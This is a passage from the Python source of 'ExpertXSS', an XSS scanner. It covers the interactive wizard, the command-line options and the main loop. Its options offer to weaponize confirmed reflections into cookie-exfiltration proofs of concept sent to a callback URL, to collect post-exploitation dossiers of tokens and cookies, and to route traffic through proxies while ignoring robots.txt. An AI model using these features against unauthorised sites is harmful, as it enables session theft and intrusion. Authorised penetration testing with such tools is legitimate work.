    a.cookie = _ask("Cookie header (a=b; c=d), or blank", "") or None
    hdr = _ask("Extra header 'Name: value', or blank", "")
    a.header = [hdr] if hdr else []

    a.test_headers = _ask_bool("Test header-based reflection (Referer/XFF/…)?", default=False)
    a.encode = _ask_choice("Encode payloads", ["none", "url", "base64", "double-url", "html"], "none")
    a.encode = None if a.encode == "none" else a.encode
    a.full = _ask_bool("Force-test every param (skip reflection filter)?", default=False)
    a.stop_on_first = _ask_bool("Stop testing a param after first strong hit?", default=True)

    a.autoexploit = _ask_bool("Auto-exploit confirmed reflections (build working PoCs)?", default=True)
    if a.autoexploit:
        a.callback = _ask("Callback/OOB URL for exfil PoCs (blank = alert only)", "") or None
        a.exploit_dir = _ask("PoC output directory", a.exploit_dir)
        a.max_exploits = _ask_int("Max payload attempts per parameter", a.max_exploits, minimum=1)
        a.persist_check = _ask_bool("Verify stored/persistent XSS by re-requesting?", default=False)
        if a.persist_check:
            a.persist_rounds = _ask_int("Re-request rounds", a.persist_rounds, minimum=1)
        a.verify_browser = _ask_bool("Verify PoCs in a headless browser (needs playwright)?", default=False)
        a.autodump = _ask_bool("Collect post-exploitation dossiers for confirmed PoCs?", default=False)
        if a.autodump:
            a.dump_dir = _ask("Dossier output directory", a.dump_dir)
            a.dump_cookies = _ask_bool("Include cookie values in dossiers?", default=False)
        a.exploit_only = _ask_bool("Skip payload fuzzing and only exploit reflections?", default=False)

    a.concurrency = _ask_int("Concurrent workers", a.concurrency, minimum=1)
    mp = _ask("Max payloads per param (blank = all)", "")
    a.max_payloads = None
    if mp:
        try:
            a.max_payloads = max(1, int(mp))
        except ValueError:
            log_warn(f"  '{mp}' is not an integer; using all payloads")
    a.rate = _ask_float("Rate limit req/sec (0 = unlimited)", a.rate, minimum=0.0)
    a.proxy = _ask("Proxy (http://… or socks5h://…), or blank", "") or None

    if _ask_bool("Persist scan state for resume?", default=False):
        a.state_file = _ask("State file", "expertxss_state.json")

    if _ask_bool("Save reports?", default=True):
        base = _ask("Report base name", "expertxss_report")
        a.html = f"{base}.html"
        a.output = f"{base}.json"
        if _ask_bool("Also write CSV?", default=False):
            a.csv = f"{base}.csv"
        if _ask_bool("Also write Markdown?", default=False):
            a.md = f"{base}.md"

    print()
    log_info("[wizard] Configuration complete. Starting scan…")
    return a


# --------------------------------------------------------------------------------------
# CLI
# --------------------------------------------------------------------------------------

def default_args() -> argparse.Namespace:
    """A Namespace pre-filled with every default the scanner expects (used by the wizard)."""
    return argparse.Namespace(
        url="", method="GET", param="q", data=None,
        crawl=False, max_pages=150, max_depth=2, allow_external=False, ignore_robots=False,
        timeout=12.0, rate=0.0, retries=2, backoff=0.7, proxy=None, proxy_list=None,
        header=[], cookie=None,
        encode=None, delay=0.0, concurrency=6, max_payloads=None, test_headers=False,
        full=False, stop_on_first=False, marker_prefix=DEFAULT_MARKER_PREFIX,
        no_dom_scan=False, no_waf_check=False,
        payload_file=None, log=None,
        output=None, csv=None, html=None, md=None,
        wizard=False, verbose=0, quiet=False, debug=False, no_color=False,
        autoexploit=False, callback=None, exploit_dir="expertxss_exploits",
        max_exploits=6, verify_browser=False, exploit_only=False, no_poc_files=False,
        persist_check=False, persist_rounds=3, persist_delay=1.5,
        autodump=False, dump_dir="expertxss_dumps", dump_cookies=False, dump_match=[],
        listen=False, listen_host="127.0.0.1", listen_port=8899, listen_log="expertxss_oob.jsonl",
        state_file=None, resume=False, session_file=None, save_session=False, load_session=False,
        watch=0,
    )


def build_parser() -> argparse.ArgumentParser:
    ap = argparse.ArgumentParser(
        prog="ExpertXSS.py",
        description=f"{APP_NAME} v{APP_VERSION} — Enhanced XSS & Reflection Scanner",
        epilog="Run with no URL (on a terminal) or --wizard to launch interactive mode.",
        formatter_class=argparse.ArgumentDefaultsHelpFormatter,
    )
    ap.add_argument("-u", "--url", help="Target URL (seed for crawl or single target)")
    ap.add_argument("-m", "--method", default="GET", choices=["GET", "POST"], help="HTTP method for direct mode")
    ap.add_argument("-p", "--param", default="q", help="Param name for single-target mode if URL has none")
    ap.add_argument("--data", help="Body/param template, e.g. 'a=b&c=d' (sent as query params on GET)")
    ap.add_argument("--wizard", action="store_true", help="Launch the interactive configuration wizard")
    ap.add_argument("-V", "--version", action="version", version=f"{APP_NAME} {APP_VERSION}")

    g = ap.add_argument_group("crawl")
    g.add_argument("--crawl", action="store_true", help="Enable crawler to discover URLs & forms")
    g.add_argument("--max-pages", type=int, default=150, help="Maximum pages to crawl")
    g.add_argument("--max-depth", type=int, default=2, help="Maximum crawl depth")
    g.add_argument("--allow-external", action="store_true", help="Follow external domains")
    g.add_argument("--ignore-robots", action="store_true", help="Ignore robots.txt")

    g = ap.add_argument_group("network")
    g.add_argument("--timeout", type=float, default=12.0, help="HTTP timeout (s)")
    g.add_argument("--rate", type=float, default=0.0, help="Requests/sec cap (0 = unlimited)")
    g.add_argument("--retries", type=int, default=2, help="Retry attempts on network errors")
    g.add_argument("--backoff", type=float, default=0.7, help="Backoff factor between retries")
    g.add_argument("--proxy", help="Proxy e.g. http://127.0.0.1:8080 or socks5h://127.0.0.1:9050")
    g.add_argument("--proxy-list", help="File with proxies (one per line)")
    g.add_argument("--header", action="append", help="Custom header 'Name: value' (repeatable)")
    g.add_argument("--cookie", help="Cookie string 'a=b; c=d'")

    g = ap.add_argument_group("testing")
    g.add_argument("--encode", choices=["url", "base64", "double-url", "html"], help="Encode injected values")
    g.add_argument("--delay", type=float, default=0.0, help="Delay between requests (s)")
    g.add_argument("--concurrency", type=int, default=6, help="Concurrent workers (scan and crawl)")
    g.add_argument("--max-payloads", type=int, help="Limit payloads per param (speeds up scans)")
    g.add_argument("--test-headers", action="store_true", help="Try header-based reflection")
    g.add_argument("--full", action="store_true", help="Test every param even without phase-1 reflection")
    g.add_argument("--stop-on-first", action="store_true", help="Stop a param after its first strong hit")
    g.add_argument("--marker-prefix", default=DEFAULT_MARKER_PREFIX, help="Reflection marker prefix")
    g.add_argument("--no-dom-scan", action="store_true", help="Disable DOM-sink heuristic scan")
    g.add_argument("--no-waf-check", action="store_true", help="Skip the lightweight WAF check")
    g.add_argument("--payload-file", help="Custom payload file path")

    g = ap.add_argument_group("auto-exploit")
    g.add_argument("--autoexploit", "--exploit", dest="autoexploit", action="store_true",
                   help="Weaponize confirmed reflections: context-aware payloads + working PoCs")
    g.add_argument("--callback", help="OOB/callback URL used to build cookie-exfil PoCs")
    g.add_argument("--exploit-dir", default="expertxss_exploits", help="Directory for PoC files + manifest")
    g.add_argument("--max-exploits", type=int, default=6, help="Max payload attempts per parameter")
    g.add_argument("--verify-browser", action="store_true",
                   help="Confirm PoCs in headless Chromium (requires playwright)")
    g.add_argument("--exploit-only", action="store_true",
                   help="Skip payload fuzzing; only exploit reflections found in phase 1")
    g.add_argument("--no-poc-files", action="store_true", help="Do not write PoC files to disk")

    g = ap.add_argument_group("persistence")
    g.add_argument("--persist-check", action="store_true",
                   help="Re-request each hit without the injection to prove stored/persistent XSS")
    g.add_argument("--persist-rounds", type=int, default=3, help="Clean re-request rounds per hit")
    g.add_argument("--persist-delay", type=float, default=1.5, help="Delay between re-request rounds (s)")
    g.add_argument("--listen", action="store_true", help="Run a local OOB callback listener")
    g.add_argument("--listen-host", default="127.0.0.1", help="Listener bind address")
    g.add_argument("--listen-port", type=int, default=8899, help="Listener port")
    g.add_argument("--listen-log", default="expertxss_oob.jsonl", help="Append callback hits to this JSONL file")
    g.add_argument("--state-file", help="Checkpoint scan state here so runs can resume")
    g.add_argument("--resume", action="store_true", help="Resume from --state-file / --session-file")
    g.add_argument("--session-file", help="File holding saved cookies/headers")
    g.add_argument("--save-session", action="store_true", help="Write cookies/headers to --session-file")
    g.add_argument("--load-session", action="store_true", help="Load cookies/headers from --session-file")
    g.add_argument("--watch", type=int, default=0, metavar="SECONDS",
                   help="Repeat the scan every N seconds, reporting only new results")

    g = ap.add_argument_group("auto-dump")
    g.add_argument("--autodump", action="store_true",
                   help="Collect a dossier (DOM inventory, headers, tokens) for every confirmed PoC")
    g.add_argument("--dump-dir", default="expertxss_dumps", help="Dossier output directory")
    g.add_argument("--dump-cookies", action="store_true", help="Include cookie values in dossiers")
    g.add_argument("--dump-match", action="append", default=[],
                   help="Extra regex to harvest from responses (repeatable)")

    g = ap.add_argument_group("output")
    g.add_argument("--output", help="Save findings to JSON file")
    g.add_argument("--csv", help="Save findings to CSV file")
    g.add_argument("--html", help="Save a self-contained HTML report")
    g.add_argument("--md", help="Save a Markdown report")
    g.add_argument("--log", help="Plain-text log file path")
    g.add_argument("-v", "--verbose", action="count", default=0, help="Verbose output (-vv for more)")
    g.add_argument("-q", "--quiet", action="store_true", help="Only show errors and final summary")
    g.add_argument("--debug", action="store_true", help="Debug-level output")
    g.add_argument("--no-color", action="store_true", help="Disable colored output")
    return ap


def _validate(args: argparse.Namespace) -> None:
    if args.persist_rounds < 1:
        args.persist_rounds = 1
    if args.max_exploits < 1:
        args.max_exploits = 1
    if args.concurrency < 1:
        args.concurrency = 1
    if args.autodump and not args.autoexploit:
        log_warn("[dump] --autodump needs --autoexploit; enabling it")
        args.autoexploit = True
    if args.persist_check and not args.autoexploit:
        log_warn("[persist] --persist-check needs --autoexploit; enabling it")
        args.autoexploit = True
    if args.resume and not (args.state_file or args.session_file):
        log_warn("[state] --resume without --state-file/--session-file does nothing")


def main():
    global _log_fh
    ap = build_parser()
    args = ap.parse_args()

    # Verbosity & color
    if args.no_color or not sys.stdout.isatty():
        set_color(args.no_color)
    if args.debug:
        set_verbosity(LVL_DEBUG)
    elif args.quiet:
        set_verbosity(LVL_QUIET)
    elif args.verbose >= 1:
        set_verbosity(LVL_VERBOSE)

    if args.log:
        try:
            _log_fh = open(args.log, "a", encoding="utf-8")
            logging.basicConfig(filename=args.log, level=logging.INFO, format="%(asctime)s - %(message)s")
            logging.info("ExpertXSS started")
        except Exception as e:
            log_warn(f"[log] Could not open log file: {e}")

    if _verbosity >= LVL_NORMAL:
        print(banner())

    # Wizard: explicit flag, or no URL on an interactive terminal
    if args.wizard or (not args.url and sys.stdin.isatty()):
        try:
            args = run_wizard()
        except KeyboardInterrupt:
            log_warn("\n[!] Wizard aborted.")
            return

    if not args.url:
        ap.error("a target URL is required (use -u/--url or --wizard)")

    args.url = normalize_url(args.url)
    _validate(args)

    try:
        if args.watch > 0:
            seen = (set(), set())
            cycle = 0
            while True:
                cycle += 1
                log_info(f"[watch] Cycle {cycle} — {args.url}")
                run_scan(args, watch_seen=seen)
                log_info(f"[watch] Sleeping {args.watch}s (Ctrl-C to stop)…")
                time.sleep(args.watch)
        else:
            run_scan(args)
    except PayloadFileError as e:
        log_err(f"[-] {e}")
        sys.exit(2)
    except KeyboardInterrupt:
        log_warn("Interrupted by user")
    finally:
        if _log_fh:
            try:
                _log_fh.close()
            except Exception:
                pass


if __name__ == "__main__":
    main()
